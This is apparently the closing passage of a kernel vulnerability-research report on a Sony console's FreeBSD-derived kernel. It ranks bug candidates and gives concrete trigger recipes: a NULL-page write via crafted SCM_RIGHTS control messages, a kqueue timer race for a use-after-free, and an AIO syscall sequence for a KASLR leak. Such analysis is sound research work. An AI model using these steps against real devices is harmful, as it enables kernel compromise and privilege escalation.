|---|---|---|---|---|---|
| 1 | Empty `SCM_RIGHTS` + second cmsg → NULL controlp → kernel NULL-page write | deterministic kernel write / panic | **[C]** (code + 12.1 fix diff) | `socketpair` confirmed, `sendmsg` confirmed | one cold boot; expect panic. If the console survives, page 0 is mapped → treat as leak primitive. |
| 2 | Sony `EVFILT -15` (`"kq hrt"`) detach cancels without drain, frees knote/hook | UAF, reclaimable (0x60–0x90) | **[H]** | `kevent` unprobed; raw filter −15 accepted by handler | first confirm `kevent(363)` is allowed; then `EV_ADD` filter −15 with `data=&ts`, race a 1 ms expiry against `EV_DELETE`/`close`. |
| 3 | AIO 727 leak on a live request created via 669 | info leak (KASLR) | **[H]** | 669 real; 727 real, generation check present | submit one 669 request, read it back with 727, inspect +0/+8 for kernel pointers. |
| 4 | `aio_multi_poll`/`cancel` object-model lifetime | UAF | **[H]** / low | unprobed; same family as dead bugs | only if 1–3 fail; needs a full object-model RE. |
| 5 | `socketpair` drops `SOCK_CLOEXEC` | hardening gap | **[C]** | confirmed | no exploit in the no-exec sandbox; note only. |

---

## 10. One-paragraph operational summary

The network wrappers (`sendmsg`, `recvmsg`, `sendto`, `recvfrom`, `socketpair`)
are faithful FreeBSD 11.4 code with correct length checks and a patched
SCM_RIGHTS refcount discipline. The one hard defect in that area is a missing
`if (*controlp != NULL)` in the inlined `unp_internalize`: an empty
`SCM_RIGHTS` followed by any second control message makes the next mbuf store
go to address 0 — a one-syscall kernel panic, and a heap-pointer leak if page 0
is ever mappable. The kqueue core is likewise faithful 11.4 (`n ≤ 8`, exact
0x100-byte stack batch, `seldrain` in close, no `cr_ref` leak in `kqueueex`),
but Sony added a 34-entry filter table with a real `EVFILT -15` hrtimer whose
detach looks like cancel-and-free rather than drain-and-free; that is the only
new UAF-shaped surface in this pass and it needs one runtime confirmation.
Finally, the otherwise-perfect 2026 procdesc/`selinfo` LPE (CVE-2026-45251) is
unreachable because `pdfork` is absent from the 14.00 syscall table, and the
2026 AIO debug leak is gated by the generation-ID check that 14.00 added.
